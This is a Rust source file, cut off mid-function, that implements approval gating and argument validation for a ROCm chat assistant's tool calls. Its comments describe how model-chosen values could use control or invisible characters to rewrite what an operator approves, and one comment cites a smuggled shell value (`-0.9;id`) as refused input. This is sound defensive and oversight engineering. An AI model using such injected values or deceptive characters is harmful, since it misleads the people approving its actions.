// Copyright © Advanced Micro Devices, Inc., or its affiliates.
//
// SPDX-License-Identifier: MIT

//! The chat assistant's tool-call policy: which `rocm` commands and bridge
//! tools a model may request, which of them run immediately, and which need
//! the user's approval first.
//!
//! `validate_chat_tool_call` and the `validate_chat_*_tool_call` family
//! reject malformed or unsafe requests (a CPU or public-bind `serve`, a
//! protected install folder, a service id or watcher mode that does not parse);
//! `chat_rocm_command_action` and `chat_rocm_command_action_from_args` sort a
//! `rocm` argv into a read-only command or one that needs approval
//! (`ChatRocmCommandAction`); `chat_tool_approval_request` builds the approval
//! prompt (`ChatToolApprovalRequest`) the dashboard shows;
//! `chat_tool_call_is_read_only` is the one yes/no a caller asks before
//! running a call; and `rocm_chat_tool_requested_args` and
//! `rocm_chat_tool_requested_command` turn a tool call into the argv and the
//! one-line command it stands for.
//!
//! `validate_chat_tool_call` also refuses a call with a nested `arguments` field,
//! so an approval card and the command it approves cannot read different
//! payloads. A call the model chose gets `validate_model_chosen_*` too: no
//! paste-unsafe or invisible character, and a `serve` held to long options, one
//! model and a plain value alphabet. Outside its tests this module calls nothing
//! in `chat.rs` (which re-exports its items as `chat::<item>`) or
//! `freeform_planner.rs`, so the planner can call it without importing `chat`.

use crate::rocm_argv::{
    chat_cli_arg_value, chat_cli_arg_value_checked, chat_cli_has_flag, ensure_flag,
    format_structured_tool_call, serve_args_request_cpu_device,
};
use crate::service_launch::is_loopback_host;
use crate::services_text::validate_service_id;
use crate::shell_quote::{has_terminal_control_character, paste_unsafe_character};
use crate::{providers, therock};
use anyhow::{Context, Result, bail};
use rocm_core::{DEFAULT_LOCAL_HOST, builtin_watcher};
use std::path::Path;

#[derive(Debug, Clone, Eq, PartialEq)]
pub(crate) enum ChatRocmCommandAction {
    ReadOnly(Vec<String>),
    Approval {
        args: Vec<String>,
        pending_title: String,
        command_title: String,
    },
}

fn push_optional_json_cli_arg(
    args: &mut Vec<String>,
    object: &serde_json::Map<String, serde_json::Value>,
    flag: &str,
    key: &str,
) {
    if let Some(value) = json_string(object, key) {
        args.push(flag.to_owned());
        args.push(value);
    }
}

pub(crate) fn json_string(
    object: &serde_json::Map<String, serde_json::Value>,
    key: &str,
) -> Option<String> {
    object
        .get(key)
        .and_then(serde_json::Value::as_str)
        .map(str::to_owned)
        .filter(|value| !value.trim().is_empty())
}

#[derive(Debug, Clone, Eq, PartialEq)]
pub(crate) struct ChatToolApprovalRequest {
    pub pending_title: String,
    pub command_title: String,
    pub args: Vec<String>,
    pub display_command: Option<String>,
    pub explanation: Option<String>,
}

pub(crate) fn chat_tool_approval_request(
    call: &providers::ChatToolCall,
    assistant_explanation: Option<&str>,
) -> Result<ChatToolApprovalRequest> {
    validate_chat_tool_call(call)?;
    if call.name == "rocm_command" {
        let ChatRocmCommandAction::Approval {
            args,
            pending_title,
            command_title,
        } = chat_rocm_command_action(call)?
        else {
            bail!("ROCm command tool is read-only and does not need approval");
        };
        // `pending_title` is deliberately short (e.g. "Install driver"); don't
        // read that as all the approver sees. The full `rocm` argv rides
        // along via `display_command` below and is what the approval body
        // actually renders (see `dash_seam.rs`'s `RocmToolExecutor::execute`).
        return Ok(ChatToolApprovalRequest {
            pending_title,
            command_title,
            display_command: Some(format_structured_tool_call("rocm", &args)),
            args,
            explanation: assistant_explanation
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .map(str::to_owned),
        });
    }
    // `proposal_action` (approve/reject) executes in-process in
    // `run_internal_mcp_call` — it has NO CLI argv, so build its approval
    // request directly rather than through `rocm_chat_tool_requested_args`.
    if call.name == "proposal_action" {
        let object = call
            .arguments
            .as_object()
            .context("proposal_action arguments must be a JSON object")?;
        let proposal_id = json_string(object, "proposal_id")
            .context("proposal_action requires non-empty `proposal_id`")?;
        let action =
            json_string(object, "action").context("proposal_action requires non-empty `action`")?;
        let pending_title = match action.as_str() {
            "approve" => "Approve proposal",
            "reject" => "Reject proposal",
            other => bail!("proposal_action `{other}` does not require approval"),
        };
        return Ok(ChatToolApprovalRequest {
            pending_title: pending_title.to_owned(),
            command_title: "Reviews".to_owned(),
            display_command: Some(format!("proposal {proposal_id}")),
            args: Vec::new(),
            explanation: assistant_explanation
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .map(str::to_owned),
        });
    }
    let args = rocm_chat_tool_requested_args(call)
        .with_context(|| format!("ROCm tool `{}` is missing required arguments", call.name))?;
    let (pending_title, command_title) = match call.name.as_str() {
        "install_sdk" => ("Install ROCm", "Install"),
        "install_engine" => ("Install engine", "Engine"),
        "launch_server" => ("Start local model server", "Serve"),
        "stop_server" => ("Stop local model server", "Services"),
        "watcher_enable" => ("Enable automation", "Automations"),
        "watcher_disable" => ("Disable automation", "Automations"),
        other => bail!("ROCm tool `{other}` is read-only or unsupported for approval"),
    };
    // Same as the `rocm_command` arm above: `pending_title` is short by
    // design — the full command line rides along in `display_command` and
    // is what the approval body renders, not just this title.
    Ok(ChatToolApprovalRequest {
        pending_title: pending_title.to_owned(),
        command_title: command_title.to_owned(),
        display_command: rocm_chat_tool_requested_command(call),
        args,
        explanation: assistant_explanation
            .map(str::trim)
            .filter(|value| !value.is_empty())
            .map(str::to_owned),
    })
}

pub(crate) fn validate_chat_tool_call(call: &providers::ChatToolCall) -> Result<()> {
    // First, because every refusal below names the tool: a model-chosen name
    // carrying a control character would otherwise reach the terminal inside
    // the very error that rejects it. This one names nothing.
    if has_terminal_control_character(&call.name) {
        bail!("local assistant requested a ROCm tool whose name contains a control character");
    }
    if !call.arguments.is_object() {
        bail!("ROCm tool `{}` arguments must be a JSON object", call.name);
    }
    // No ROCm tool takes a parameter called `arguments` (held by the
    // `no_rocm_tool_declares_an_arguments_parameter` tests in
    // `providers/tool_schema.rs` and in `rocm-dash-tui`'s `agent/tools.rs`).
    // A call that carries one holds a second payload next to the first, and
    // the approval card and the command it approves must never be able to
    // read different ones.
    if call.arguments.get("arguments").is_some() {
        bail!(
            "ROCm tool `{}` arguments must not contain a nested `arguments` field",
            call.name
        );
    }
    reject_control_characters_in_tool_arguments(&call.name, &call.arguments)?;
    match call.name.as_str() {
        "examine"
        // `doctor` is the dash-side LLM tool + `/doctor` overlay name for the
        // same machine inspection the bin exposes as `examine`. Accept it as an
        // alias so a model-issued `doctor` call resolves end-to-end.
        | "doctor"
        | "bridge_snapshot"
        | "gpu_snapshot"
        | "engines"
        | "services"
        | "service_logs"
        | "automations"
        | "natural_language_plan"
        | "path_exists"
        | "port_status"
        | "rocm_command"
        | "update_check"
        | "install_sdk_dry_run"
        | "install_sdk"
        | "install_engine"
        | "launch_server"
        | "stop_server"
        | "watcher_enable"
        | "watcher_disable"
        | "proposal_action" => {}
        other => bail!("local assistant requested unsupported ROCm tool `{other}`"),
    }
    match call.name.as_str() {
        "install_sdk" => validate_chat_install_sdk_tool_call(call)?,
        "install_engine" => validate_required_chat_string(call, "engine")?,
        "launch_server" => validate_chat_launch_server_tool_call(call)?,
        "service_logs" | "stop_server" => validate_chat_service_tool_call(call)?,
        "automations" => validate_optional_chat_integer(call, "event_limit", 1, 64)?,
        "natural_language_plan" => validate_required_chat_string(call, "request")?,
        "path_exists" => validate_required_chat_string(call, "path")?,
        "port_status" => validate_chat_port_status_tool_call(call)?,
        "rocm_command" => validate_chat_rocm_command_tool_call(call)?,
        "watcher_enable" => validate_chat_watcher_tool_call(call, true)?,
        "watcher_disable" => validate_chat_watcher_tool_call(call, false)?,
        "proposal_action" => validate_chat_proposal_action_tool_call(call)?,
        _ => {}
    }
    Ok(())
}

/// The tools exempt from [`reject_control_characters_in_tool_arguments`].
///
/// Deny by default: every other tool, including one added later, has its
/// whole arguments object screened before anything else looks at it. The
/// criterion that used to pick tools *in* — "its arguments reach the
/// operator's terminal" — kept missing values that reach it some other way:
/// `port_status` echoes a refused `host` in its own error, which the CLI
/// prints. A list of exceptions fails safe when it is forgotten; a list of
/// guarded tools does not.
///
/// `rocm_command` is the one exception, and it is not unscreened: its argv is
/// checked entry by entry in [`normalized_chat_rocm_command_args`], with the
/// same predicate, after trimming each entry — so screening the raw object
/// here would refuse a padded value that path legitimately accepts. Its
/// `reason` is free-form prose that is never printed.
///
/// Pinned by `every_tool_but_the_exempt_one_refuses_a_control_character_anywhere`
/// (adding a name here turns it red) and
/// `an_unknown_tool_is_screened_before_it_is_rejected` (going back to an
/// allow-list turns it red).
const CHAT_TOOLS_SCREENING_THEIR_OWN_ARGUMENTS: [&str; 1] = ["rocm_command"];

/// Refuse a model-supplied string argument carrying a terminal control or
/// format character, for every tool not in
/// [`CHAT_TOOLS_SCREENING_THEIR_OWN_ARGUMENTS`].
///
/// Those values are printed: into the command preview an operator approves,
/// into the `request plan` / `execution` blocks `rocm <request>` emits, into
/// the plan text `natural_language_plan` returns, into a refusal that echoes
/// the value it refused, and — for `path_exists` — into a tool-result block
/// with no gate at all. All of it
/// reaches a terminal as bytes, so a `\r` returns the cursor to column one and
/// a CSI sequence erases the line; the model, not this code, then chooses what
/// the operator reads. Quoting cannot fix that: `'…'` makes the byte literal to
/// a *shell*, not to a terminal.
///
/// Scope note, so the guarantee is not overread: this covers model-supplied
/// *arguments*, which are refused. Model-supplied *prose* — the reply, tool
/// results, an error quoting either — cannot be refused, so `rocm chat` cleans
/// it instead, with [`rocm_core::terminal::sanitize_terminal_text`].
///
/// Walks the whole arguments object rather than naming fields, so a new
/// argument on one of these tools inherits the guarantee instead of having to
/// remember it.
fn reject_control_characters_in_tool_arguments(
    tool: &str,
    arguments: &serde_json::Value,
) -> Result<()> {
    if CHAT_TOOLS_SCREENING_THEIR_OWN_ARGUMENTS.contains(&tool) {
        return Ok(());
    }
    reject_control_characters(tool, arguments)
}

fn reject_control_characters(tool: &str, arguments: &serde_json::Value) -> Result<()> {
    match arguments {
        serde_json::Value::String(value) => {
            if has_terminal_control_character(value) {
                // The wording is load-bearing for the per-tool test, which
                // asserts this refusal rather than merely `is_err()` — several
                // of these tools would refuse a hostile value for some other
                // reason, and a test that accepted any error would pass with
                // this guard removed.
                bail!(
                    "ROCm tool `{tool}` argument contains a control character; \
                     it would rewrite what the operator reads"
                );
            }
            Ok(())
        }
        serde_json::Value::Array(values) => values
            .iter()
            .try_for_each(|value| reject_control_characters(tool, value)),
        serde_json::Value::Object(entries) => entries
            .values()
            .try_for_each(|value| reject_control_characters(tool, value)),
        _ => Ok(()),
    }
}

/// The checks a tool call gets when the *model* chose it, on top of
/// [`validate_chat_tool_call`], which every call gets whoever made it.
///
/// Two rules, both about the command line `rocm chat` and the dashboard print
/// for the operator to approve or paste — the argv the call is rendered as
/// ([`model_rendered_argv`]), not the JSON it arrived in, so a field that is
/// never printed (a `rocm_command` `reason`) is never refused:
///
/// * no argument may carry a [`paste_unsafe_character`], which a Windows shell
///   reads as syntax however the line is quoted;
/// * a model-requested `serve` uses only options `rocm serve` has, and names
///   its model and every option value only with
///   [`is_model_requested_serve_token`] characters.
///
/// A tool that renders no command line (`path_exists`, `natural_language_plan`,
/// the other read-only tools) has nothing to check here; the plan
/// `natural_language_plan` returns is checked on its own, by
/// [`validate_model_chosen_plan`].
///
/// Not part of [`validate_chat_tool_call`] on purpose. That function also
/// checks calls the CLI builds from what the user typed — an install folder
/// named in the prompt, say — and a value the user typed is theirs to use. So
/// the callers that receive a call from a model run this as well: the chat
/// turn for the calls in the provider's reply, and the dashboard's tool
/// executor. Run it after [`validate_chat_tool_call`], so a value carrying a
/// control character is refused for that first and never echoed.
pub(crate) fn validate_model_chosen_tool_call(call: &providers::ChatToolCall) -> Result<()> {
    match model_rendered_argv(call)? {
        Some(args) => validate_model_chosen_argv(&args, "local assistant"),
        None => Ok(()),
    }
}

/// The `rocm` argv (without the program name) a model's tool call is shown
/// as, or `None` for a tool that shows no command line. Derived from
/// [`rocm_chat_tool_requested_args`], the same function that renders the
/// approval card and the `advanced manual command:` line, so a tool that
/// starts rendering a command is checked without being listed anywhere.
/// `install_sdk_dry_run` previews `rocm install sdk` with the same fields, and
/// `rocm_command` is checked on the argv as the model wrote it, before the
/// flags the policy adds.
fn model_rendered_argv(call: &providers::ChatToolCall) -> Result<Option<Vec<String>>> {
    match call.name.as_str() {
        "rocm_command" => normalized_chat_rocm_command_args(call).map(Some),
        "install_sdk_dry_run" => Ok(rocm_chat_tool_requested_args(&providers::ChatToolCall {
            name: "install_sdk".to_owned(),
            ..call.clone()
        })),
        _ => Ok(rocm_chat_tool_requested_args(call)),
    }
}

/// [`validate_model_chosen_tool_call`]'s two rules for a whole `rocm` argv
/// (without the program name): a `rocm_command`, the provider planner's
/// `tool_call`, or a tool's rendered argv. `actor` opens each refusal.
pub(crate) fn validate_model_chosen_argv(args: &[String], actor: &str) -> Result<()> {
    check_model_chosen_argv(args, actor, Placeholders::Refused)
}

/// The plans `natural_language_plan` returned for a request the *model*
/// wrote, each a `rocm` argv as it is printed in the plan's `tool_call:` lines.
///
/// The request is prose, and the planner turns words from it into argv values
/// — an install folder, a model name — so the line it prints holds values the
/// model chose as surely as a tool call does. The same two rules apply, except
/// that a planner placeholder such as `<model>` is the planner's own text, not
/// a value, and passes.
pub(crate) fn validate_model_chosen_plan(planned: &[Vec<String>]) -> Result<()> {
    planned.iter().try_for_each(|args| {
        check_model_chosen_argv(
            args,
            "the plan for the local assistant's request",
            Placeholders::Allowed,
        )
    })
}

/// [`validate_model_chosen_plan`] over the result of a `natural_language_plan`
/// tool call: the `planned_args` it reports beside the rendered text. Read
/// from the result rather than planned again, because a provider-assisted plan
/// need not come out the same twice. Call it before the result is shown.
///
/// A result without `planned_args` as a list of string lists is refused, so
/// a result whose plans cannot be read is never shown unchecked. That includes
/// an `isError` envelope: the tool reports a failed plan as an error of the
/// call (`chat::mcp_bridge`'s `natural_language_plan` arm returns only
/// `internal_mcp_tool_success`), so an envelope without plans is not one it
/// produces, and refusing it costs nothing.
pub(crate) fn validate_model_chosen_plan_result(result: &serde_json::Value) -> Result<()> {
    let planned = result
        .pointer("/structuredContent/planned_args")
        .and_then(serde_json::Value::as_array)
        .and_then(|plans| {
            plans
                .iter()
                .map(|args| {
                    args.as_array()?
                        .iter()
                        .map(|arg| arg.as_str().map(str::to_owned))
                        .collect::<Option<Vec<_>>>()
                })
                .collect::<Option<Vec<_>>>()
        })
        .with_context(|| {
            format!(
                "the plan for the local assistant's request could not be read. {NOTHING_CHANGED}"
            )
        })?;
    validate_model_chosen_plan(&planned)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Placeholders {
    Refused,
    Allowed,
}

/// The one argument the free-form planner writes where it has no value yet:
/// a `rocm serve` with no model named. Shared with `freeform_planner.rs`, which
/// writes it, so the plan check exempts exactly that string, and only as the
/// model of a `serve`, the one place the planner writes it.
pub(crate) const PLAN_MODEL_PLACEHOLDER: &str = "<model>";

fn is_plan_placeholder(arg: &str) -> bool {
    arg == PLAN_MODEL_PLACEHOLDER
}

fn check_model_chosen_argv(args: &[String], actor: &str, placeholders: Placeholders) -> Result<()> {
    let command = command_head(args);
    let is_serve = args.first().is_some_and(|first| first == "serve");
    for (index, arg) in args.iter().enumerate() {
        if placeholders == Placeholders::Allowed
            && is_serve
            && index == 1
            && is_plan_placeholder(arg)
        {
            continue;
        }
        reject_unpasteable_value(actor, &command, arg)?;
        reject_invisible_value(actor, &command, arg)?;
    }
    if args
        .first()
        .is_some_and(|first| first.eq_ignore_ascii_case("serve"))
    {
        validate_model_requested_serve_argv(args, actor, placeholders)?;
    }
    Ok(())
}

/// `rocm` plus the subcommand words at the head of `args`, for naming the
/// command a refused value belongs to: `rocm install sdk`, `rocm serve`. A word
/// is taken only while it names a subcommand of the command before it in the
/// real clap tree, so the command named exists, and nothing the model chose
/// beyond a subcommand name is ever echoed by it.
fn command_head(args: &[String]) -> String {
    let cli = <crate::Cli as clap::CommandFactory>::command();
    let mut command = &cli;
    let mut head = vec!["rocm"];
    for arg in args {
        let Some(subcommand) = command.find_subcommand(arg.as_str()) else {
            break;
        };
        head.push(arg.as_str());
        command = subcommand;
    }
    head.join(" ")
}

/// Whether `name`, spelled exactly as the model wrote it, is a subcommand of
/// `rocm <parent>` in the real clap tree. clap matches subcommand names
/// case-sensitively and the call runs with the model's spelling, so an approval
/// card is offered only for a spelling clap accepts. It judges the subcommand
/// word alone, not the flags or values after it.
fn is_subcommand_of(parent: &str, name: Option<&String>) -> bool {
    name.is_some_and(|name| {
        <crate::Cli as clap::CommandFactory>::command()
            .find_subcommand(parent)
            .is_some_and(|parent| parent.find_subcommand(name).is_some())
    })
}

/// The refusal for a `rocm <parent>` call whose second word is missing or is
/// not one of its subcommands, naming the ones it has. The model's own word is
/// not echoed, as in [`command_head`].
fn subcommand_refusal(parent: &str) -> String {
    let cli = <crate::Cli as clap::CommandFactory>::command();
    let names = cli
        .find_subcommand(parent)
        .map(|parent| {
            parent
                .get_subcommands()
                .filter(|subcommand| !subcommand.is_hide_set())
                .map(clap::Command::get_name)
                .collect::<Vec<_>>()
                .join(", ")
        })
        .unwrap_or_default();
    format!(
        "local assistant cannot use this form of the {parent} command; it needs one of its \
         subcommands: {names}"
    )
}

/// How every model-only refusal ends. "Nothing was changed" rather than
/// "nothing was run": the refusal can follow a read-only check the same reply
/// asked for, which did run, but nothing that changes the machine runs from a
/// chat turn without approval, and the refused call never reaches one.
const NOTHING_CHANGED: &str =
    "Nothing was changed, and no command was offered to paste for this call.";

/// Refuse a model-chosen `value` holding any invisible character, the single
/// joiner or presentation selector [`has_terminal_control_character`] lets
/// through included. That exemption is for a value a person typed, where an
/// emoji folder name is theirs; a model has no use for one, and after a plain
/// character it makes two values look identical on the approval card while
/// naming different things.
fn reject_invisible_value(actor: &str, command: &str, value: &str) -> Result<()> {
    if value.chars().any(rocm_core::terminal::is_display_altering) {
        let value = value.escape_default();
        bail!(
            "{actor} chose the argument \"{value}\" for `{command}`, which holds an invisible \
             character that would make it look like a different value. {NOTHING_CHANGED} If you \
             meant that value, supply it yourself by running `{command}` with it"
        );
    }
    Ok(())
}

/// Refuse `value` if it holds a [`paste_unsafe_character`]. The message names
/// the character and the command, never the whole line: printing the line is
/// what the refusal exists to avoid. The value and the character are shown
/// escaped to ASCII (`escape_default`), so a typographic quote reaches a
/// console on any code page as `\u{2019}` rather than as mojibake; the value
/// has already passed the control-character check.
fn reject_unpasteable_value(actor: &str, command: &str, value: &str) -> Result<()> {
    if let Some(character) = paste_unsafe_character(value) {
        let value = value.escape_default();
        let character = character.escape_default();
        bail!(
            "{actor} chose the argument \"{value}\" for `{command}`, and its '{character}' is not \
             safe on a command line meant to be pasted: a Windows shell reads it as syntax \
             (PowerShell a single quote, cmd.exe characters such as & or %). {NOTHING_CHANGED} If \
             you meant that value, supply it yourself by running `{command}` with it"
        );
    }
    Ok(())
}

/// The characters a model may use in a `rocm serve` model reference or option
/// value it asks for: ASCII letters and digits and `. _ - / : @ + \`, at most
/// 256 of them, not starting with `-`.
///
/// That covers model ids (`qwen2.5-7b-instruct`, `Qwen/Qwen2.5-7B-Instruct`),
/// tags and quantisations (`qwen2.5:7b`, `repo:Q4_K_M`), revisions
/// (`repo@main`) and local model files on Linux and Windows
/// (`/models/a.gguf`, `C:\models\a.gguf`), and nothing a shell, a terminal or
/// a second reading could take for anything but those. The `serve` line is the
/// one a model is most likely to be asked for, and a model reference has no
/// business carrying `;`, `$`, a quote or a space, so such a value is refused
/// rather than quoted and left to the operator to read correctly. A model file
/// whose path has a space in it can still be served by running `rocm serve`
/// directly; `rocm serve` itself is not held to this.
fn is_model_requested_serve_token(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 256
        && !value.starts_with('-')
        && value.chars().all(|character| {
            character.is_ascii_alphanumeric()
                || matches!(character, '.' | '_' | '-' | '/' | ':' | '@' | '+' | '\\')
        })
}

fn validate_model_requested_serve_token(
    actor: &str,
    what: &str,
    value: &str,
    placeholders: Placeholders,
) -> Result<()> {
    if placeholders == Placeholders::Allowed && is_plan_placeholder(value) {
        return Ok(());
    }
    if !is_model_requested_serve_token(value) {
        let value = value.escape_default();
        bail!(
            "{actor} requested serve {what} \"{value}\"; only letters, digits and \
             `. _ - / : @ + \\` are accepted, not starting with `-`. {NOTHING_CHANGED} To serve \
             anything else, run `rocm serve` yourself"
        );
    }
    Ok(())
}

/// Hold a model-requested `serve` argv to the shape a model has any reason to
/// ask for: every `--option` one `rocm serve` actually has, its value — the
/// next argument, or attached as `--option=value` — and the model reference
/// held to [`is_model_requested_serve_token`], and no short or unknown option.
///
/// The options are read from the CLI definition itself, so an option added to
/// `rocm serve` is accepted without being listed here, and one that is not
/// there cannot be used to slide a value past the check. A value has to be a
/// serve token, so it cannot begin with `-` either: `--gpu-memory-utilization
/// -0.9;id` is refused, not read as a flag followed by nothing.
fn validate_model_requested_serve_argv(
    args: &[String],
    actor: &str,
    placeholders: Placeholders,
) -> Result<()> {
    let cli = <crate::Cli as clap::CommandFactory>::command();
    let serve = cli
        .find_subcommand("serve")
        .context("the CLI definition has no serve command")?;
    let mut tokens = args.iter().skip(1);
    let mut models = 0_usize;
    while let Some(token) = tokens.next() {
        if let Some(long) = token.strip_prefix("--") {
            let (name, attached) = match long.split_once('=') {
                Some((name, value)) => (name, Some(value)),
                None => (long, None),
            };
            let Some(option) = serve
                .get_arguments()
                .find(|argument| argument.get_long() == Some(name))
            else {
                bail!(
                    "{actor} requested serve option \"--{}\", which `rocm serve` does not have. \
                     {NOTHING_CHANGED}",
                    name.escape_default()
                );
            };
            let what = format!("`--{name}` value");
            if let Some(value) = attached {
                validate_model_requested_serve_token(actor, &what, value, placeholders)?;
            } else if option.get_action().takes_values() {
                let Some(value) = tokens.next() else {
                    bail!(
                        "{actor} requested serve option `--{name}` without a value. {NOTHING_CHANGED}"
                    );
                };
                validate_model_requested_serve_token(actor, &what, value, placeholders)?;
            }
        } else {
            // The model reference, or a lone `-x`: a model-requested serve uses
            // long options only, and the token check refuses a leading `-`.
            validate_model_requested_serve_token(actor, "model", token, placeholders)?;
            models += 1;
        }
    }
    // Exactly one model reference. A `launch_server` model of
    // `--allow-public-bind` renders as an option, not a model, and leaves
    // none; that line must not be offered either.
    if models != 1 {
        bail!(
            "{actor} requested a serve with {models} model references instead of one. \
             {NOTHING_CHANGED} To serve anything else, run `rocm serve` yourself"
        );
    }
    Ok(())
}

/// Validate a `proposal_action` chat-tool call: `proposal_id` must be a
/// non-empty string and `action` must be one of show | approve | reject.
fn validate_chat_proposal_action_tool_call(call: &providers::ChatToolCall) -> Result<()> {
    let object = call
        .arguments
        .as_object()
        .context("proposal_action arguments must be a JSON object")?;
    let proposal_id = json_string(object, "proposal_id")
        .context("proposal_action requires non-empty `proposal_id`")?;
    if proposal_id.len() > 128 {
        bail!("proposal_id too long");
    }
    let action =
        json_string(object, "action").context("proposal_action requires non-empty `action`")?;
    if !matches!(action.as_str(), "show" | "approve" | "reject") {
        bail!("proposal_action `action` must be one of show, approve, reject");
    }
    Ok(())
}

fn validate_chat_install_sdk_tool_call(call: &providers::ChatToolCall) -> Result<()> {
    let object = call
        .arguments
        .as_object()
        .context("install_sdk arguments must be a JSON object")?;
    let channel = json_string(object, "channel").unwrap_or_else(|| "release".to_owned());
    if !matches!(channel.as_str(), "release" | "nightly") {
        bail!("local assistant requested unsupported TheRock channel `{channel}`");
    }
    let format = json_string(object, "format").unwrap_or_else(|| "wheel".to_owned());
    if !matches!(format.as_str(), "wheel" | "tarball") {
        bail!("local assistant requested unsupported TheRock install format `{format}`");
    }
    if rocm_core::runtime_is_windows() && format != "wheel" {
        bail!("local assistant cannot request `{format}` installs on Windows; use wheel");
    }
    let version = json_string(object, "version");
    let build_date = json_string(object, "build_date");
    if version.is_some() && build_date.is_some() {
        bail!("local assistant cannot request both `version` and `build_date`");
    }
    if format != "wheel" && (version.is_some() || build_date.is_some()) {
        bail!(
            "local assistant can only request specific TheRock wheel versions for wheel installs"
        );
    }
    if let Some(version) = version {
        therock::RuntimeVersionSelector::version(version)?;
    }
    if let Some(build_date) = build_date {
        therock::RuntimeVersionSelector::build_date(build_date)?;
    }
    let Some(prefix) = json_string(object, "prefix") else {
        bail!(
            "local assistant must ask the user for a ROCm/TheRock install folder before requesting install_sdk"
        );
    };
    let prefix_path = Path::new(&prefix);
    if let Some(why) = chat_install_prefix_protection(prefix_path) {
        bail!(
            "local assistant cannot request install folder `{}`: it is {why}",
            prefix_path.display()
        );
    }
    Ok(())
}

fn validate_chat_launch_server_tool_call(call: &providers::ChatToolCall) -> Result<()> {
    let object = call
        .arguments
        .as_object()
        .context("launch_server arguments must be a JSON object")?;
    if object
        .get("allow_public_bind")
        .and_then(serde_json::Value::as_bool)
        .unwrap_or(false)
    {
        bail!("local assistant cannot request public network binding");
    }
    let host = json_string(object, "host").unwrap_or_else(|| DEFAULT_LOCAL_HOST.to_owned());
    if !is_loopback_host(&host) {
        bail!("local assistant cannot request non-local host `{host}`");
    }
    // A malformed `port` must be rejected here, not silently dropped by the
    // argv builder and left to fall through to automatic port selection.
    let port = rocm_core::launch_port_argument(object.get("port"))
        .map_err(|reason| anyhow::anyhow!("ROCm tool `launch_server` argument `port` {reason}"))?;
    // `rocm serve` proves a port is free only on the exact default host; every
    // other spelling (including the loopback aliases `localhost`/`::1` this
    // check still accepts) needs an explicit port or the CLI call refuses
    // later with a less actionable error. See `is_canonical_loopback_host`.
    if port.is_none() && !rocm_core::is_canonical_loopback_host(&host) {
        bail!(
            "local assistant must supply an explicit `port` for host `{host}`; automatic port \
             selection is only supported on the default host {DEFAULT_LOCAL_HOST}"
        );
    }
    if object
        .get("device")
        .and_then(serde_json::Value::as_str)
        .is_some_and(|device| device.to_ascii_lowercase().contains("cpu"))
    {
        bail!("local assistant cannot request CPU execution; ROCm GPU execution is required");
    }
    Ok(())
}

fn validate_chat_service_tool_call(call: &providers::ChatToolCall) -> Result<()> {
    let object = call
        .arguments
        .as_object()
        .context("service tool arguments must be a JSON object")?;
    let service_id =
        json_string(object, "service_id").context("service tool requires `service_id`")?;
    validate_service_id(&service_id)?;
    if call.name == "service_logs" {
        validate_optional_chat_integer(call, "lines", 1, 500)?;
    }
    Ok(())
}

fn validate_chat_watcher_tool_call(call: &providers::ChatToolCall, allow_mode: bool) -> Result<()> {
    let object = call
        .arguments
        .as_object()
        .context("watcher tool arguments must be a JSON object")?;
    let watcher = json_string(object, "watcher").context("watcher tool requires `watcher`")?;
    if watcher.len() > 128 {
        bail!("watcher id too long");
    }
    if builtin_watcher(&watcher).is_none() {
        bail!("local assistant requested unknown watcher `{watcher}`");
    }
    if let Some(mode) = json_string(object, "mode") {
        if !allow_mode {
            bail!("local assistant cannot set `mode` when disabling a watcher");
        }
        if !matches!(mode.as_str(), "observe" | "propose" | "contained") {
            bail!("local assistant requested unsupported watcher mode `{mode}`");
        }
    }
    Ok(())
}

fn validate_chat_port_status_tool_call(call: &providers::ChatToolCall) -> Result<()> {
    let object = call
        .arguments
        .as_object()
        .context("port_status arguments must be a JSON object")?;
    let host = json_string(object, "host").unwrap_or_else(|| DEFAULT_LOCAL_HOST.to_owned());
    if !is_loopback_host(&host) {
        bail!("local assistant cannot inspect non-local host `{host}`");
    }
    let Some(port) = object.get("port").and_then(serde_json::Value::as_u64) else {
        bail!("ROCm tool `port_status` requires integer `port`");
    };
    if !(1..=u64::from(u16::MAX)).contains(&port) {
        bail!("ROCm tool `port_status` argument `port` must be between 1 and 65535");
    }
    Ok(())
}

fn validate_required_chat_string(call: &providers::ChatToolCall, key: &str) -> Result<()> {
    let object = call
        .arguments
        .as_object()
        .context("tool arguments must be a JSON object")?;
    json_string(object, key)
        .with_context(|| format!("ROCm tool `{}` requires non-empty `{key}`", call.name))?;
    Ok(())
}

fn validate_optional_chat_integer(
    call: &providers::ChatToolCall,
    key: &str,
    min: u64,
    max: u64,
) -> Result<()> {
    let object = call
        .arguments
        .as_object()
        .context("tool arguments must be a JSON object")?;
    let Some(value) = object.get(key) else {
        return Ok(());
    };
    let Some(value) = value.as_u64() else {
        bail!(
            "ROCm tool `{}` argument `{key}` must be an integer",
            call.name
        );
    };
    if value < min || value > max {
        bail!(
            "ROCm tool `{}` argument `{key}` must be between {min} and {max}",
            call.name
        );
    }
    Ok(())
}

fn validate_chat_rocm_command_tool_call(call: &providers::ChatToolCall) -> Result<()> {
    chat_rocm_command_action(call).map(|_| ())
}

pub(crate) fn chat_rocm_command_action(
    call: &providers::ChatToolCall,
) -> Result<ChatRocmCommandAction> {
    let args = normalized_chat_rocm_command_args(call)?;
    chat_rocm_command_action_from_args(args)
}

pub(crate) fn normalized_chat_rocm_command_args(
    call: &providers::ChatToolCall,
) -> Result<Vec<String>> {
    let object = call
        .arguments
        .as_object()
        .context("rocm_command arguments must be a JSON object")?;
    let values = object
        .get("args")
        .and_then(serde_json::Value::as_array)
        .context("rocm_command requires `args`")?;
    if values.is_empty() || values.len() > 64 {
        bail!("rocm_command `args` must contain 1 to 64 strings");
    }
    let mut args = Vec::with_capacity(values.len());
    for value in values {
        let arg = value
            .as_str()
            .map(str::trim)
            .filter(|value| !value.is_empty())
            .context("rocm_command `args` entries must be non-empty strings")?;
        // Every control character, not only NUL/LF/CR. These args are rendered
        // into the approval card and the `advanced manual command:` line, which
        // reach a terminal as bytes — an ESC or a C1 CSI there redraws what the
        // operator is reading just as effectively as a `\r`, and this list used
        // to let both through. See `has_terminal_control_character`.
        if has_terminal_control_character(arg) {
            bail!("rocm_command arguments must not contain control characters");
        }
        if arg.len() > 512 {
            bail!("rocm_command argument is too long");
        }
        args.push(arg.to_owned());
    }
    if args
        .first()
        .is_some_and(|arg| arg.eq_ignore_ascii_case("rocm"))
    {
        args.remove(0);
    }
    if args.is_empty() {
        bail!("rocm_command args should omit the leading `rocm` program name");
    }
    if let Some(reason) = object.get("reason")
